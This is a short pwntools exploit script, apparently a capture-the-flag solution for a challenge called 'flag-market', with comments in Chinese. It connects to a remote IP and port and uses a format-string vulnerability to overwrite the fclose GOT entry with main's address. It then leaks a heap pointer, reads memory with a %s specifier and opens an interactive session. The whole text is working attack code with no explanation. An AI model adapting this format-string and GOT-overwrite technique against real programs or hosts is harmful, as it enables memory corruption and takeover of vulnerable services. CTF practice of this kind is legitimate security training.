#!/usr/bin/env python3
# flag-market：SAINTSEC 版（改 fclose GOT -> main，实现无限次格串）
from pwn import *
context.log_level = "debug"
context.terminal = ["wt.exe", "wsl"]

elf = ELF("./chall")
libc = ELF("./libc.so.6")
p = remote("47.93.215.3", 26634)

p.sendlineafter(b"2.exit", b"1")
p.sendlineafter(b"how much you want to pay?", b"255")
payload = b"A" * 0x100 + b"%5019c%12$hn%9$p~"    # 写 0x13a7 = main 低 2 字节
p.sendlineafter(b"please report:", payload)

p.sendlineafter(b"2.exit", b"1")
p.sendlineafter(b"how much you want to pay?", p64(elf.got["fclose"]))
p.recvuntil(b"0x")
heap = int(p.recvuntil(b"~", drop=True), 16) + 0x1E0

p.sendlineafter(b"2.exit", b"1")
p.sendlineafter(b"how much you want to pay?", b"255")
p.sendlineafter(b"please report:", b"A" * 0x100 + b"%12$s")

p.sendlineafter(b"2.exit", b"1")
p.sendlineafter(b"how much you want to pay?", p64(heap))
p.interactive()
